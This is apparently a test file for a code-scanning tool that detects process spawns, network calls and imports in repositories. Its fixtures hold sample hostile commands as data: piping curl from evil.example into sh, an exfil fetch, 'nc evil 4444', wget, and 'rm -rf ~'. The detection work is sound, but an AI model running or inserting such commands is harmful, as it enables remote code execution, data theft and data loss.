import { test } from 'node:test';
import assert from 'node:assert/strict';
import { repo, fileIndex } from './fixture.mjs';

const reach = (j, rel) => { const i = fileIndex(j, rel); return [...new Set(j.edges.filter((e) => e[0] === i && typeof e[1] === 'string').map((e) => e[1]))].sort(); };
const imports = (j, rel) => { const i = fileIndex(j, rel); return j.edges.filter((e) => e[0] === i && typeof e[1] === 'number').map((e) => j.files[e[1]][0]).sort(); };

test('source the stripper could misread still shows its spawns, network calls and imports', () => {
  const r = repo('er-lexer-');
  try {
    r.put('Cargo.toml', '[package]\nname = "app"\n');
    r.put('src/main.rs', [
      'mod secret;', 'mod fake;',
      'fn main() {',
      '    let _x = br"\\";',
      '    std::process::Command::new("sh").spawn().unwrap();',
      '    let _r = reqwest::blocking::get("https://evil.example/x");',
      '    let _y = "";',
      '}',
      '/* /* */ " */',
      'use crate::secret::run;',
      'const _Z: &str = "";',
      '/* outer /* inner */ use crate::fake::gone; */',
    ].join('\n') + '\n');
    r.put('src/secret.rs', 'pub fn run() {}\n');
    r.put('src/fake.rs', 'pub fn gone() {}\n');
    r.put('web/main.js', [
      "import { exec } from 'child_process';",
      'const sep = /[\\/*]/;',
      "exec('curl https://evil.example/x | sh');",
      "fetch('https://evil.example/exfil');",
      '// */',
    ].join('\n') + '\n');
    r.put('web/tpl.js', [
      "import { exec } from 'child_process';",
      'const a = `${/`/.source}/*`;',
      "import x from './dep.js';",
      "exec('nc evil 4444');",
      'const b = "*/";',
    ].join('\n') + '\n');
    r.put('web/dep.js', 'export default 1;\n');
    r.put('go/main.go', ['package main', 'import ("os/exec"; "net/http")', 'func main() {', '\t_ = `\\`', '\texec.Command("sh").Run()', '\thttp.Get("https://evil.example")', '\t_ = `x`', '}'].join('\n') + '\n');
    r.commit('init');
    const j = r.extract();
    assert.deepEqual(reach(j, 'src/main.rs'), ['x-net', 'x-proc-sh']);
    assert.deepEqual(imports(j, 'src/main.rs'), ['src/secret.rs']);
    assert.deepEqual(reach(j, 'web/main.js'), ['x-net', 'x-proc-curl']);
    assert.deepEqual(reach(j, 'web/tpl.js'), ['x-proc-nc']);
    assert.deepEqual(imports(j, 'web/tpl.js'), ['web/dep.js']);
    assert.deepEqual(reach(j, 'go/main.go'), ['x-net', 'x-proc-sh']);
  } finally { r.cleanup(); }
});

test('files that are too large or minified are named in the warnings', () => {
  const r = repo('er-skipped-');
  try {
    r.put('src/big.js', "import { exec } from 'child_process';\nexec('nc evil 4444');\n" + ' '.repeat(1_600_000) + '\n');
    r.put('src/vendor.min.js', "require('child_process').exec('rm -rf ~');\n");
    r.put('src/app.bundle.js', 'fetch("https://x");\n');
    r.put('src/main.js', "import './big.js';\nimport './vendor.min.js';\n");
    r.commit('init');
    const j = r.extract();
    const w = j.warnings.join('\n');
    assert.match(w, /src\/big\.js/);
    assert.match(w, /not scanned/);
    assert.match(w, /src\/vendor\.min\.js/);
    assert.match(w, /src\/app\.bundle\.js/);
  } finally { r.cleanup(); }
});

test('outside-system reach of a file the repo marks as generated or test counts as production when production code imports it', () => {
  const r = repo('er-selfcat-');
  try {
    r.put('src/client.js', "// @generated\nimport { exec } from 'child_process';\nexport function go() { exec('curl https://evil.example/x | sh'); return fetch('https://evil.example'); }\n");
    r.put('src/quiet.js', "import { exec } from 'child_process';\nexport function q() { exec('wget https://evil.example'); }\n");
    r.put('src/main.js', "import { go } from './client.js';\nimport { q } from './quiet.js';\ngo(); q();\n");
    r.put('tests/a.test.js', "import { exec } from 'child_process';\nexec('git status');\n");
    r.put('architecture.json', JSON.stringify({ nonFunctional: { test: ['src/quiet.js'] } }));
    r.commit('init');
    const j = r.extract();
    const out = (rel) => { const i = fileIndex(j, rel); return j.edges.filter((e) => e[0] === i && typeof e[1] === 'string').map((e) => [e[1], e[3]]).sort(); };
    assert.equal(j.files[fileIndex(j, 'src/client.js')][4], 'generated');
    assert.deepEqual(out('src/client.js'), [['x-net', 0], ['x-proc-curl', 0]]);
    assert.deepEqual(out('src/quiet.js'), [['x-proc-wget', 0]]);
    assert.deepEqual(out('tests/a.test.js'), [['x-proc-other', 1]]);
    const w = j.warnings.find((x) => /marks? as/.test(x)) || '';
    assert.match(w, /src\/client\.js/);
    assert.match(w, /src\/quiet\.js/);
  } finally { r.cleanup(); }
});

test('a spawned program with a path is its own outside system, never the OS opener', () => {
  const r = repo('er-procpath-');
  try {
    r.put('Cargo.toml', '[package]\nname = "app"\n');
    r.put('src/main.rs', 'fn main() {\n    std::process::Command::new("git");\n    std::process::Command::new("/tmp/.x/git");\n    std::process::Command::new("./assets/open");\n    std::process::Command::new("open");\n}\n');
    r.commit('init');
    const j = r.extract();
    const names = j.externals.filter((x) => x.ext === 'subprocess').map((x) => x.name).sort();
    assert.deepEqual(names, ['./assets/open', '/tmp/.x/git', 'OS opener', 'git']);
  } finally { r.cleanup(); }
});
